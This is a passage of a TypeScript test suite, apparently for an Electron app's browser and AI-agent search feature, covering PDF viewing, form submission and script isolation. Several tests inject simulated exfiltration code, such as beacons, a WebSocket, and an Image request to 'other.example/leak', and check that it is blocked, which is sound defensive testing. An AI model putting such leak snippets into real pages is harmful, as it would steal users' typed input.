        await new Promise<void>((resolve) => contents.once('dom-ready', () => resolve()))
        return registry.snapshot().tabs[0]
      })
      respond!()
      await image
      const displayed = await ready
      finishImage!()
      await navigation
      assert.equal(pending.url, `${origin}/page`)
      assert.equal(pending.documentReady, false)
      assert.equal(pending.loading, true)
      assert.equal(displayed.documentReady, true)
      assert.equal(displayed.loading, true)
    } finally {
      respond?.()
      finishImage?.()
      server.closeAllConnections()
      await new Promise<void>((resolve) => server.close(() => resolve()))
      await application.close()
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'browser renders an inline PDF and scopes viewer failures to its document',
  { timeout: 30_000 },
  async (context) => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-pdf-'))
    const pdf = await readFile(join(DESKTOP_ROOT, 'e2e/fixtures/data/minimal-project/sample.pdf'))
    let revalidated = false
    const server = createServer((request, response) => {
      if (request.url === '/redirect') {
        response.writeHead(302, { location: '/document' }).end()
        return
      }
      if (request.url === '/page.pdf') {
        response.setHeader('content-type', 'text/html')
        response.end(
          '<main>Ordinary HTML</main><iframe src="chrome-extension://mhjfbmdgcfjbbpaeojofohoefgiehjai/index.html"></iframe>'
        )
        return
      }
      response.setHeader('etag', '"pdf-fixture"')
      response.setHeader('cache-control', 'no-cache')
      if (request.headers['if-none-match'] === '"pdf-fixture"') {
        revalidated = true
        response.writeHead(304).end()
        return
      }
      response.setHeader('content-type', 'application/pdf')
      response.end(pdf)
    })
    server.listen(0, '127.0.0.1')
    await once(server, 'listening')
    const address = server.address()
    assert.ok(address && typeof address !== 'string')
    const origin = `http://127.0.0.1:${address.port}`
    const application = await launchRegistryProbe(origin, temporary)
    try {
      await application.evaluate(async (_electron, origin) => {
        const state = globalThis as unknown as BrowserFixture
        await state.ready
        await state.registry.dispatch({ kind: 'open', input: `${origin}/redirect` })
        state.browserWindow.show()
        await state.registry.dispatch({
          kind: 'bounds',
          tabId: state.registry.snapshot().tabs[0].tabId,
          x: 0,
          y: 0,
          width: 800,
          height: 600,
          visible: true,
        })
      }, origin)
      const page = application
        .windows()
        .find((candidate) => candidate.url() === `${origin}/document`)
      assert.ok(page)
      let viewer = page.frames().find((frame) => frame !== page.mainFrame())
      assert.ok(viewer)
      await viewer.waitForURL('chrome-extension://mhjfbmdgcfjbbpaeojofohoefgiehjai/index.html', {
        timeout: 10_000,
      })
      await viewer.locator('pdf-viewer').waitFor({ state: 'attached', timeout: 10_000 })
      await viewer
        .locator('viewer-toolbar:not([loading_])')
        .waitFor({ state: 'attached', timeout: 10_000 })
      assert.equal(await viewer.locator('viewer-page-selector input').inputValue(), '1')
      assert.equal(
        await application.evaluate(
          () =>
            (globalThis as unknown as BrowserFixture).registry.snapshot().tabs[0].navigationError
        ),
        null
      )
      await page.reload({ waitUntil: 'load' })
      viewer = page.frames().find((frame) => frame !== page.mainFrame())
      assert.ok(viewer)
      await viewer.waitForURL('chrome-extension://mhjfbmdgcfjbbpaeojofohoefgiehjai/index.html', {
        timeout: 10_000,
      })
      await viewer
        .locator('viewer-toolbar:not([loading_])')
        .waitFor({ state: 'attached', timeout: 10_000 })
      assert.equal(await viewer.locator('viewer-page-selector input').inputValue(), '1')
      assert.equal(revalidated, true)
      await viewer
        .addScriptTag({
          url: 'chrome-extension://mhjfbmdgcfjbbpaeojofohoefgiehjai/missing-pdf-regression.js',
        })
        .catch(() => undefined)
      assert.equal(
        await application.evaluate(
          () =>
            (globalThis as unknown as BrowserFixture).registry.snapshot().tabs[0].navigationError
        ),
        BROWSER_ERROR.navigationFailed
      )
      await application.evaluate(async (_electron, origin) => {
        const { registry } = globalThis as unknown as BrowserFixture
        await registry.dispatch({
          kind: 'navigate',
          tabId: registry.snapshot().tabs[0].tabId,
          input: `${origin}/page.pdf`,
        })
      }, origin)
      await page.getByText('Ordinary HTML').waitFor()
      await page.frameLocator('iframe').locator('body').waitFor({ state: 'attached' })
      assert.equal(await page.frameLocator('iframe').locator('pdf-viewer').count(), 0)
      assert.equal(
        await application.evaluate(
          () =>
            (globalThis as unknown as BrowserFixture).registry.snapshot().tabs[0].navigationError
        ),
        null
      )
    } catch (error) {
      context.diagnostic(
        JSON.stringify(
          await application.evaluate(() => {
            const state = globalThis as unknown as BrowserFixture
            const contents = state.registry.target(state.registry.snapshot().tabs[0].tabId)
            return {
              logs: state.logs,
              frames: contents.mainFrame.framesInSubtree.map((frame) => ({
                url: frame.url,
                id: frame.frameTreeNodeId,
                parent: frame.parent?.frameTreeNodeId,
              })),
            }
          })
        )
      )
      throw error
    } finally {
      await application.evaluate(async () => {
        const state = globalThis as unknown as BrowserFixture
        await state.registry.dispose()
        state.browserWindow.destroy()
      })
      await application.close()
      server.closeAllConnections()
      await new Promise<void>((resolve) => server.close(() => resolve()))
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

for (const shownParent of [true, false])
  test(
    `product search delivers native input without the Playwright precommit bypass (${shownParent ? 'shown' : 'hidden'} parent)`,
    { timeout: 30_000 },
    async (context) => {
      const temporary = await mkdtemp(join(tmpdir(), 'browser-search-native-input-'))
      const fixture = nativeFixture(context, () => rm(temporary, { recursive: true, force: true }))
      const application = await fixture.launch(() =>
        launchRegistryProbe('', temporary, false, join(temporary, 'home'), false, true)
      )
      try {
        const result = await application.evaluate(async ({ app, WebContentsView }, shownParent) => {
          const state = globalThis as unknown as BrowserFixture
          await state.ready
          await state.browserWindow.loadURL(
            'data:text/html,<input id="owner" value="unchanged" autofocus>'
          )
          if (shownParent) {
            state.browserWindow.show()
            state.browserWindow.focus()
            state.browserWindow.webContents.focus()
          }
          const target = await state.registry.createSearchTarget()
          const initial = state.registry.agentNavigationTarget(target.tabId).contents
          const requests: string[] = []
          await initial.session.protocol.handle('https', (request) => {
            requests.push(request.url)
            return new Response(
              new URL(request.url).pathname === '/'
                ? '<form action="/search"><input id="query" name="q" value="replace existing text"><button id="submit" type="submit">Search</button></form>'
                : '<main>Result</main>',
              { headers: { 'content-type': 'text/html; charset=utf-8' } }
            )
          })
          try {
            await state.registry.agentNavigate(
              target.tabId,
              'https://www.bing.com/',
              'https://www.bing.com'
            )
            const contents = state.registry.agentTarget(target.tabId).contents
            const view = state.browserWindow.contentView.children.find(
              (child) => child instanceof WebContentsView && child.webContents === contents
            ) as WebContentsView
            view.setBounds({ x: 1, y: 2, width: 10, height: 10 })
            await state.registry.dispatch({
              kind: 'bounds',
              tabId: target.tabId,
              x: 1,
              y: 2,
              width: 10,
              height: 10,
              visible: true,
            })
            const presentation = {
              visible: view.getVisible(),
              bounds: view.getBounds(),
              javascript: (
                contents as WebContents & { getLastWebPreferences(): WebPreferences }
              ).getLastWebPreferences().javascript,
              webdriver: await contents.executeJavaScriptInIsolatedWorld(1003, [
                { code: 'navigator.webdriver' },
              ]),
              ownerDisabledFeatures: (
                state.browserWindow.webContents as WebContents & {
                  getLastWebPreferences(): WebPreferences
                }
              ).getLastWebPreferences().disableBlinkFeatures,
              backgroundThrottling: contents.getBackgroundThrottling(),
              ownerBackgroundThrottling: state.browserWindow.webContents.getBackgroundThrottling(),
            }
            const prepared = await state.registry.prepareSearchForm(
              target.tabId,
              {
                landingUrl: 'https://www.bing.com/',
                resultUrl: 'https://www.bing.com/search',
                inputSelector: '#query',
                submitSelector: '#submit',
                queryParameter: 'q',
                fields: {},
              },
              'native input',
              new AbortController().signal
            )
            await state.registry.executeSearchForm(prepared, () => true)
            const renderDeadlineMs = 5_000
            let renderTimer: ReturnType<typeof setTimeout> | undefined
            let resultRendered: unknown
            try {
              resultRendered = await Promise.race([
                contents.executeJavaScriptInIsolatedWorld(1003, [
                  {
                    code: 'new Promise(resolve => requestAnimationFrame(() => requestAnimationFrame(() => resolve(document.readyState === "complete" && innerWidth > 0 && innerHeight > 0))))',
                  },
                ]),
                new Promise((_, reject) => {
                  renderTimer = setTimeout(
                    () => reject(new Error('result rendering stalled')),
                    renderDeadlineMs
                  )
                }),
              ])
            } finally {
              clearTimeout(renderTimer)
            }
            return {
              requests,
              presentation,
              resultRendered,
              visibleAfter: view.getVisible(),
              ownerVisible: state.browserWindow.isVisible(),
              url: state.registry.agentTarget(target.tabId).url,
              bypass: app.commandLine.hasSwitch('allow-pre-commit-input'),
              disabledFeatures: app.commandLine.getSwitchValue('disable-features'),
              ownerActiveElement: await state.browserWindow.webContents.executeJavaScript(
                'document.activeElement?.id'
              ),
              ownerValue: await state.browserWindow.webContents.executeJavaScript(
                'document.querySelector("#owner").value'
              ),
              logs: state.logs.filter((line) => line.startsWith('[browser-search-')),
            }
          } finally {
            target.close()
          }
        }, shownParent)
        assert.equal(result.bypass, false)
        assert.equal(result.disabledFeatures, '')
        assert.equal(result.presentation.visible, false)
        assert.equal(result.visibleAfter, false)
        assert.equal(result.ownerVisible, shownParent)
        assert.equal(result.resultRendered, true)
        assert.equal(result.presentation.webdriver, false)
        assert.equal(result.presentation.ownerDisabledFeatures, undefined)
        assert.equal(result.presentation.javascript, false)
        assert.equal(result.presentation.backgroundThrottling, false)
        assert.equal(result.presentation.ownerBackgroundThrottling, true)
        assert.ok(result.presentation.bounds.width > 0 && result.presentation.bounds.height > 0)
        assert.equal(result.url, 'https://www.bing.com/search?q=native+input')
        assert.deepEqual(result.requests, ['https://www.bing.com/', result.url])
        assert.equal(result.ownerActiveElement, 'owner')
        assert.equal(result.ownerValue, 'unchanged')
        assert.ok(result.logs.some((line) => line.includes('"phase":"completed"')))
        const rendering = result.logs
          .filter((line) => line.startsWith('[browser-search-render] '))
          .map((line) => JSON.parse(line.slice('[browser-search-render] '.length)))
        assert.ok(rendering.filter((event) => event.phase === 'document-ready').length >= 2)
        assert.ok(rendering.some((event) => event.phase === 'layout'))
        assert.ok(
          rendering.every(
            (event) => event.visible === false && event.backgroundThrottling === false
          )
        )
      } finally {
        await fixture.close()
      }
    }
  )

test(
  'product search uses form.submit without serializing the named submitter',
  { timeout: 30_000 },
  async () => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-search-submitter-'))
    const application = await launchRegistryProbe('', temporary)
    try {
      const results = await application.evaluate(async () => {
        const state = globalThis as unknown as BrowserFixture
        await state.ready
        const results = []
        for (const position of [
          'middle',
          'first',
          'last',
          'throwing-log',
          'hidden-control',
          'textarea',
        ]) {
          state.throwSearchLogs = position === 'throwing-log'
          const target = await state.registry.createSearchTarget()
          const initial = state.registry.agentNavigationTarget(target.tabId).contents
          const requests: string[] = []
          const input =
            position === 'textarea'
              ? '<textarea id="sb_form_q" name="q"></textarea>'
              : '<input id="sb_form_q" name="q" type="search">'
          const submit =
            position === 'hidden-control'
              ? '<input id="sb_form_go" type="submit" name="search" value="" hidden aria-hidden="true">'
              : '<input id="sb_form_go" type="submit" name="search" value=""><label id="search_icon" for="sb_form_go">Search</label>'
          const hidden = '<input type="hidden" name="form" value="QBLH">'
          const controls =
            position === 'first'
              ? submit + input + hidden
              : position === 'last'
                ? input + hidden + submit
                : input + submit + hidden
          await initial.session.protocol.handle('https', (request) => {
            requests.push(request.url)
            return new Response(
              new URL(request.url).pathname === '/'
                ? `<form action="/search">${controls}</form>`
                : '<main>Result</main>',
              { headers: { 'content-type': 'text/html; charset=utf-8' } }
            )
          })
          await state.registry.agentNavigate(
            target.tabId,
            'https://cn.bing.com/',
            'https://cn.bing.com'
          )
          const config = {
            landingUrl: 'https://cn.bing.com/',
            resultUrl: 'https://cn.bing.com/search',
            inputSelector: '#sb_form_q',
            submitSelector: '#search_icon, #sb_form_go[hidden]:not(form:has(#search_icon) *)',
            queryParameter: 'q',
            submitter: { name: 'search', value: '' },
            fields: { form: { pattern: '^QBLH$', maxLength: 4 } },
          }
          const prepared = await state.registry.prepareSearchForm(
            target.tabId,
            config,
            '中文 a&b',
            new AbortController().signal
          )
          config.submitter.value = 'changed outside frozen plan'
          await state.registry.executeSearchForm(prepared, () => true)
          const destination = state.registry.agentTarget(target.tabId).url
          target.close()
          const diagnostics = state.logs.filter(
            (line) => line.startsWith('[browser-search-') && line.includes(target.tabId)
          )
          results.push({
            position,
            requests,
            destination,
            prepared: prepared.destinationUrl,
            diagnostics,
          })
        }
        return results
      })
      for (const result of results) {
        const query = 'q=%E4%B8%AD%E6%96%87+a%26b'
        const parameters = `${query}&form=QBLH`
        assert.equal(result.destination, `https://cn.bing.com/search?${parameters}`)
        assert.equal(result.prepared, result.destination)
        assert.deepEqual(result.requests, ['https://cn.bing.com/', result.destination])
        const diagnostics = result.diagnostics.map(
          (line) =>
            JSON.parse(line.slice(line.indexOf('{'))) as {
              phase: string
              allowed?: boolean
            }
        )
        for (const phase of ['request-filter', 'intent-guard', 'start-guard', 'commit-guard'])
          assert.ok(
            diagnostics.some((event) => event.phase === phase && event.allowed === true),
            phase
          )
        assert.ok(diagnostics.some((event) => event.phase === 'submit_ack'))
        assert.equal(result.diagnostics.join('\n').includes('中文'), false)
        assert.equal(result.diagnostics.join('\n').includes('q='), false)
      }
    } finally {
      await application.close()
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'product search rejects named submitter mismatches, duplicates, overrides and stale values before input',
  { timeout: 30_000 },
  async () => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-search-submitter-denied-'))
    const application = await launchRegistryProbe('', temporary)
    try {
      const results = await application.evaluate(async () => {
        const state = globalThis as unknown as BrowserFixture
        await state.ready
        const results = []
        for (const scenario of [
          'unconfigured',
          'wrong-name',
          'wrong-value',
          'query-collision',
          'hidden-before',
          'hidden-after',
          'multiple-submit',
          'formaction',
          'formmethod',
          'formenctype',
          'formtarget',
          'stale-name',
          'stale-value',
        ]) {
          const target = await state.registry.createSearchTarget()
          const initial = state.registry.agentNavigationTarget(target.tabId).contents
          const requests: string[] = []
          const name =
            scenario === 'wrong-name' ? 'other' : scenario === 'query-collision' ? 'q' : 'search'
          const value = scenario === 'wrong-value' ? 'different' : ''
          const extra = '<input type="hidden" name="search" value="">'
          const override = scenario.startsWith('form') ? `${scenario}=""` : ''
          await initial.session.protocol.handle('https', (request) => {
            requests.push(request.url)
            return new Response(
              `<form action="/search"><input id="query" name="q" type="search">
            ${scenario === 'hidden-before' ? extra : ''}<input id="submit-control" type="submit" name="${name}" value="${value}" ${override}>
            <label id="submit" for="submit-control">Search</label>${scenario === 'hidden-after' ? extra : ''}
            ${scenario === 'multiple-submit' ? '<button type="submit">Other</button>' : ''}</form>`,
              { headers: { 'content-type': 'text/html; charset=utf-8' } }
            )
          })
          await state.registry.agentNavigate(
            target.tabId,
            'https://cn.bing.com/',
            'https://cn.bing.com'
          )
          const config = {
            landingUrl: 'https://cn.bing.com/',
            resultUrl: 'https://cn.bing.com/search',
            inputSelector: '#query',
            submitSelector: '#submit',
            queryParameter: 'q',
            ...(scenario === 'unconfigured'
              ? {}
              : {
                  submitter: { name: scenario === 'query-collision' ? 'q' : 'search', value: '' },
                }),
            fields: { search: { pattern: '^$', maxLength: 0 } },
          }
          const contents = state.registry.agentTarget(target.tabId).contents
          let inserted = 0
          const original = contents.debugger.sendCommand.bind(contents.debugger)
          contents.debugger.sendCommand = async (method, parameters) => {
            if (method === 'Input.insertText') inserted += 1
            return await original(method, parameters)
          }
          const error = await state.registry
            .prepareSearchForm(target.tabId, config, 'public query', new AbortController().signal)
            .then(async (prepared) => {
              if (scenario.startsWith('stale'))
                await contents.executeJavaScriptInIsolatedWorld(1003, [
                  {
                    code: `document.querySelector('#submit-control').${scenario === 'stale-name' ? 'name' : 'value'} = 'changed'; null`,
                  },
                ])
              await state.registry.executeSearchForm(prepared, () => true)
            })
            .then(
              () => 'allowed',
              (error) => error.message
            )
          target.close()
          results.push({ scenario, error, inserted, requests })
        }
        return results
      })
      for (const result of results) {
        assert.notEqual(result.error, 'allowed', result.scenario)
        assert.equal(result.inserted, 0, result.scenario)
        assert.deepEqual(result.requests, ['https://cn.bing.com/'], result.scenario)
      }
    } finally {
      await application.close()
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'product search exposes only a fresh one-use blocked homepage redirect receipt',
  { timeout: 60_000 },
  async (context) => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-search-regional-'))
    const fixture = nativeFixture(context, () => rm(temporary, { recursive: true, force: true }))
    const application = await fixture.launch(() => launchRegistryProbe('', temporary))
    try {
      const results = await application.evaluate(async () => {
        const state = globalThis as unknown as BrowserFixture
        await state.ready
        const registry = state.registry
        const requestedUrl = 'https://www.bing.com/?source=home'
        const regionalUrl = 'https://cn.bing.com/?mkt=zh-CN'
        const results = []
        for (const scenario of [
          'consume',
          'new-attempt',
          'cancel',
          'close',
          'external',
          'expired',
          'ordinary',
          'same-origin',
        ]) {
          const target =
            scenario === 'ordinary'
              ? await registry.createAgentTarget('ordinary-session')
              : await registry.createSearchTarget()
          const initial = registry.agentNavigationTarget(target.tabId).contents
          const requests: string[] = []
          await initial.session.protocol.handle('https', (request) => {
            requests.push(request.url)
            if (request.url === requestedUrl)
              return new Response(null, {
                status: 302,
                headers: {
                  location:
                    scenario === 'same-origin' ? 'https://www.bing.com/?region=cn' : regionalUrl,
                },
              })
            return new Response('<title>Loaded homepage</title>', {
              headers: { 'content-type': 'text/html; charset=utf-8' },
            })
          })
          const outcome = await registry
            .agentNavigate(target.tabId, requestedUrl, 'https://www.bing.com')
            .then(
              () => 'loaded',
              (error) => error.message
            )
          if (scenario === 'new-attempt')
            await registry.agentNavigate(
              target.tabId,
              'https://www.bing.com/stable',
              'https://www.bing.com'
            )
          if (scenario === 'cancel') registry.cancelAgentNavigation(target.tabId)
          if (scenario === 'close') target.close()
          if (scenario === 'external')
            initial.emit('did-navigate-in-page', {} as Electron.Event, 'about:blank#external', true)
          const now = Date.now
          if (scenario === 'expired') Date.now = () => now() + 60_000
          let receipt
          try {
            receipt = registry.takeSearchRedirect(target.tabId)
          } finally {
            Date.now = now
          }
          const replay = registry.takeSearchRedirect(target.tabId)
          target.close()
          results.push({ scenario, outcome, requests, receipt, replay })
        }
        return results
      })
      for (const result of results) {
        assert.equal(result.replay, null, result.scenario)
        if (result.scenario === 'consume') {
          assert.deepEqual(result.receipt, {
            requestedUrl: 'https://www.bing.com/?source=home',
            url: 'https://cn.bing.com/?mkt=zh-CN',
          })
        } else assert.equal(result.receipt, null, result.scenario)
        if (result.scenario === 'same-origin') {
          assert.equal(result.outcome, 'loaded')
          assert.deepEqual(result.requests, [
            'https://www.bing.com/?source=home',
            'https://www.bing.com/?region=cn',
          ])
        } else {
          assert.equal(result.outcome, 'navigation_outcome_unknown', result.scenario)
          assert.deepEqual(
            result.requests,
            result.scenario === 'new-attempt'
              ? ['https://www.bing.com/?source=home', 'https://www.bing.com/stable']
              : ['https://www.bing.com/?source=home'],
            result.scenario
          )
        }
      }
    } finally {
      await fixture.close()
    }
  }
)

test(
  'product search disables page scripts from birth while host inspection and native GET remain available',
  { timeout: 30_000 },
  async () => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-search-scriptless-'))
    const application = await launchRegistryProbe('', temporary)
    try {
      const result = await application.evaluate(async () => {
        const state = globalThis as unknown as BrowserFixture
        await state.ready
        const registry = state.registry
        const target = await registry.createSearchTarget()
        const initial = registry.agentNavigationTarget(target.tabId).contents
        const javascript = (contents: WebContents) =>
          (
            contents as WebContents & {
              getLastWebPreferences(): WebPreferences
            }
          ).getLastWebPreferences().javascript
        const initialJavaScript = javascript(initial)
        const requests: string[] = []
        const html = `<form action="/search" method="get"><input id="query" name="q"
        oninput="document.documentElement.dataset.input = 'ran'">
        <button id="submit" type="submit">Search</button></form>
        <script>document.documentElement.dataset.inline = 'ran';
        if (location.pathname === '/') {
          window.socket = new WebSocket('wss://127.0.0.1:9/');
          document.documentElement.dataset.socket = 'constructed';
          document.querySelector('input').addEventListener('input', () => {
            if (window.socket.readyState === WebSocket.OPEN) window.socket.send(document.querySelector('input').value);
          });
        }</script><script src="/page.js"></script>`
        const handle = (request: Request) => {
          requests.push(request.url)
          return new Response(
            new URL(request.url).pathname === '/page.js'
              ? "document.documentElement.dataset.external = 'ran'"
              : html,
            {
              headers: {
                'content-type':
                  new URL(request.url).pathname === '/page.js'
                    ? 'text/javascript'
                    : 'text/html; charset=utf-8',
              },
            }
          )
        }
        await initial.session.protocol.handle('https', handle)
        await registry.agentNavigate(target.tabId, 'https://www.bing.com/', 'https://www.bing.com')
        const contents = registry.agentTarget(target.tabId).contents
        const read = async () =>
          await contents.executeJavaScriptInIsolatedWorld(1003, [
            {
              code: `({inline: document.documentElement.dataset.inline ?? null,
          external: document.documentElement.dataset.external ?? null,
          input: document.documentElement.dataset.input ?? null,
          socket: document.documentElement.dataset.socket ?? null,
          value: document.querySelector('input').value})`,
            },
          ])
        const homepage = await read()
        const prepared = await registry.prepareSearchForm(
          target.tabId,
          {
            landingUrl: 'https://www.bing.com/',
            resultUrl: 'https://www.bing.com/search',
            inputSelector: '#query',
            submitSelector: '#submit',
            queryParameter: 'q',
            fields: {},
          },
          'public query',
          new AbortController().signal
        )
        let afterInput: unknown
        const original = contents.debugger.sendCommand.bind(contents.debugger)
        contents.debugger.sendCommand = async (method, parameters) => {
          const response = await original(method, parameters)
          if (method === 'Input.insertText') afterInput = await read()
          return response
        }
        await registry.executeSearchForm(prepared, () => true)
        const destination = registry.agentTarget(target.tabId).url
        const resultJavaScript = javascript(contents)
        const replaced = contents !== initial
        target.close()
        const ordinary = await registry.createAgentTarget('ordinary-session')
        const ordinaryInitial = registry.agentNavigationTarget(ordinary.tabId).contents
        await ordinaryInitial.session.protocol.handle('https', handle)
        await registry.agentNavigate(
          ordinary.tabId,
          'https://www.bing.com/ordinary',
          'https://www.bing.com'
        )
        const ordinaryContents = registry.agentTarget(ordinary.tabId).contents
        const ordinaryScripts = await ordinaryContents.executeJavaScript(
          '({inline:document.documentElement.dataset.inline,external:document.documentElement.dataset.external})'
        )
        const ordinaryJavaScript = javascript(ordinaryContents)
        ordinary.close()
        return {
          initialJavaScript,
          resultJavaScript,
          replaced,
          homepage,
          afterInput,
          destination,
          ordinaryJavaScript,
          ordinaryScripts,
          requests,
        }
      })
      assert.equal(result.initialJavaScript, false)
      assert.equal(result.resultJavaScript, false)
      assert.equal(result.replaced, true)
      assert.deepEqual(result.homepage, {
        inline: null,
        external: null,
        input: null,
        socket: null,
        value: '',
      })
      assert.deepEqual(result.afterInput, {
        inline: null,
        external: null,
        input: null,
        socket: null,
        value: 'public query',
      })
      assert.equal(result.destination, 'https://www.bing.com/search?q=public+query')
      assert.equal(result.ordinaryJavaScript, true)
      assert.deepEqual(result.ordinaryScripts, { inline: 'ran', external: 'ran' })
    } finally {
      await application.close()
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'product search submits a real isolated GET form and blocks host-injected input-triggered data requests',
  { timeout: 30_000 },
  async () => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-search-form-'))
    const application = await launchRegistryProbe('', temporary)
    try {
      const result = await application.evaluate(async () => {
        const state = globalThis as unknown as BrowserFixture
        await state.ready
        const registry = state.registry
        const target = await registry.createSearchTarget()
        const page = registry.agentNavigationTarget(target.tabId).contents
        const requests: Array<{ url: string; method: string }> = []
        await page.session.protocol.handle('https', (request) => {
          requests.push({ url: request.url, method: request.method })
          const homepage = new URL(request.url).pathname === '/'
          return new Response(
            homepage
              ? `<form action="/search" method="get">
          <input id="sb_form_q" name="q" type="search"><input name="form" type="hidden" value="QBLH">
          <button id="search_icon" type="submit">Search</button></form>`
              : '<main id="b_results">Result</main>',
            { headers: { 'content-type': 'text/html; charset=utf-8' } }
          )
        })
        await registry.agentNavigate(target.tabId, 'https://www.bing.com/', 'https://www.bing.com')
        await registry.agentTarget(target.tabId).contents.executeJavaScriptInIsolatedWorld(1003, [
          {
            code: `
          document.querySelector('input').addEventListener('input', () => {
            document.documentElement.dataset.hostAttack = 'ran';
            fetch('/input-post', {method:'POST', body:'secret'}).catch(() => {});
            fetch('/input-get?q=secret').catch(() => {});
            navigator.sendBeacon('/input-beacon', 'secret');
            new Image().src = 'https://other.example/leak?q=secret';
            new Image().src = '/collect?term=' + encodeURIComponent(document.querySelector('input').value);
            const script = document.createElement('script');
            script.src = '/script/' + encodeURIComponent(document.querySelector('input').value);
            document.body.append(script);
          }); null`,
          },
        ])
        const prepared = await registry.prepareSearchForm(
          target.tabId,
          {
            landingUrl: 'https://www.bing.com/',
            resultUrl: 'https://www.bing.com/search',
            inputSelector: '#sb_form_q',
            submitSelector: '#search_icon',
            queryParameter: 'q',
            fields: { form: { pattern: '^[A-Za-z0-9_-]{1,32}$', maxLength: 32 } },
          },
          '中文 a&b',
          new AbortController().signal
        )
        const scope = {
          sessionId: 'search-session',
          instanceId: 'search-instance',
          productTurnId: 'product-turn',
          turnId: 'search-turn',
          generation: 1,
          interruptGeneration: 0,
          lifecycleEpoch: 1,
        }
        const grants = state.createSearchGrants({
          scope: () => scope,
          target: (tabId) => registry.agentTarget(tabId),
          policy: () => ({ revision: 1, decision: 'allow' }),
          navigatePolicy: () => ({ revision: 1, decision: 'allow' }),
        })
        const read = grants.prepareRead({
          sessionId: scope.sessionId,
          turnId: scope.turnId,
          requestId: 'read-home',
          tabId: target.tabId,
          intent: 'Inspect search form',
        })
        const authority = await grants.acquireSnapshot({
          scope,
          requestId: read.requestId,
          proofId: read.proofId,
          tabId: target.tabId,
        })
        const search = grants.issueSearch({
          authority,
          requestId: 'submit-query',
          url: prepared.destinationUrl,
          query: '中文 a&b',
          parameter: 'q',
        })
        grants.claimSearch(search)
        const invalidations: string[] = []
        const unsubscribe = registry.onAgentTargetInvalidated((tabId, kind, reason) => {
          if (tabId === target.tabId) {
            grants.revokeTab(tabId, kind === 'target' && reason === 'navigation')
            invalidations.push(kind)
          }
        })
        const source = registry.agentTarget(target.tabId)
        let hostAttack = false
        const original = source.contents.debugger.sendCommand.bind(source.contents.debugger)
        source.contents.debugger.sendCommand = async (method, parameters) => {
          const response = await original(method, parameters)
          if (method === 'Input.insertText')
            hostAttack = await source.contents.executeJavaScriptInIsolatedWorld(1003, [
              { code: "document.documentElement.dataset.hostAttack === 'ran'" },
            ])
          return response
        }
        const forged = await registry
          .executeSearchForm({ ...prepared }, () => true)
          .then(
            () => 'allowed',
            (error) => error.message
          )
        await registry.executeSearchForm(prepared, () => grants.validateSearch(search))
        const destination = registry.agentTarget(target.tabId)
        const replay = await registry
          .executeSearchForm(prepared, () => true)
          .then(
            () => 'allowed',
            (error) => error.message
          )
        const grantValid = grants.validateSearch(search)
        unsubscribe()
        target.close()
        return {
          requests,
          destination: destination.url,
          prepared: prepared.destinationUrl,
          grantValid,
          sameInstance: source.instanceId === destination.instanceId,
          generationChanged: source.generation < destination.generation,
          invalidations,
          forged,
          replay,
          hostAttack,
        }
      })
      assert.equal(
        result.destination,
        'https://www.bing.com/search?q=%E4%B8%AD%E6%96%87+a%26b&form=QBLH'
      )
      assert.equal(result.prepared, result.destination)
      assert.equal(result.sameInstance, true)
      assert.equal(result.generationChanged, true)
      assert.equal(result.grantValid, true)
      assert.equal(result.hostAttack, true)
      assert.ok(result.invalidations.length > 0)
      assert.ok(result.invalidations.every((kind) => kind === 'target'))
      assert.match(result.forged, /form_stale/)
      assert.match(result.replay, /form_stale/)
      assert.deepEqual(result.requests, [
        { url: 'https://www.bing.com/', method: 'GET' },
        { url: result.destination, method: 'GET' },
      ])
    } finally {
      await application.close()
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'product search revalidates changed form payloads before atomic submission and rejects stale scope',
  { timeout: 60_000 },
  async () => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-search-form-denied-'))
    const application = await launchRegistryProbe('', temporary)
    try {
      const results = await application.evaluate(async () => {
        const state = globalThis as unknown as BrowserFixture
        await state.ready
        const registry = state.registry
        const results = []
        for (const scenario of [
          'hidden',
          'cross-origin',
          'wrong-path',
          'duplicate-query',
          'changed-query',
          'method-post',
          'revoked',
          'aborted',
        ]) {
          const target = await registry.createSearchTarget()
          const page = registry.agentNavigationTarget(target.tabId).contents
          const requests: string[] = []
          await page.session.protocol.handle('https', (request) => {
            requests.push(request.url)
            return new Response(
              `<form action="/search" method="get"><input id="sb_form_q" name="q" type="search">
            <input name="form" type="hidden" value="QBLH"><button id="search_icon" type="submit">Search</button></form>`,
              { headers: { 'content-type': 'text/html; charset=utf-8' } }
            )
          })
          await registry.agentNavigate(
            target.tabId,
            'https://www.bing.com/',
            'https://www.bing.com'
          )
          const signal = new AbortController()
          const prepared = await registry.prepareSearchForm(
            target.tabId,
            {
              landingUrl: 'https://www.bing.com/',
              resultUrl: 'https://www.bing.com/search',
              inputSelector: '#sb_form_q',
              submitSelector: '#search_icon',
              queryParameter: 'q',
              fields: { form: { pattern: '^[A-Za-z0-9_-]{1,32}$', maxLength: 32 } },
            },
            'public query',
            signal.signal
          )
          const contents = registry.agentTarget(target.tabId).contents
          const changes: Record<string, string> = {
            hidden:
              "document.querySelector('form').insertAdjacentHTML('beforeend', '<input type=hidden name=extra value=secret>')",
            'cross-origin':
              "document.querySelector('form').action = 'https://other.example/search'",
            'wrong-path': "document.querySelector('form').action = '/other'",
            'duplicate-query':
              "document.querySelector('form').insertAdjacentHTML('beforeend', '<input type=hidden name=q value=extra>')",
            'changed-query': "document.querySelector('input').value = 'different'",
            'method-post': "document.querySelector('form').method = 'post'",
          }
          if (changes[scenario])
            await contents.executeJavaScriptInIsolatedWorld(1003, [
              {
                code: `document.querySelector('input').addEventListener('input', () => { ${changes[scenario]} }); null`,
              },
            ])
          let authorized = true
          const original = contents.debugger.sendCommand.bind(contents.debugger)
          if (scenario === 'revoked' || scenario === 'aborted') {
            contents.debugger.sendCommand = async (method, parameters) => {
              const result = await original(method, parameters)
              if (method === 'Input.insertText') {
                if (scenario === 'aborted') signal.abort()
                else authorized = false
              }
              return result
            }
          }
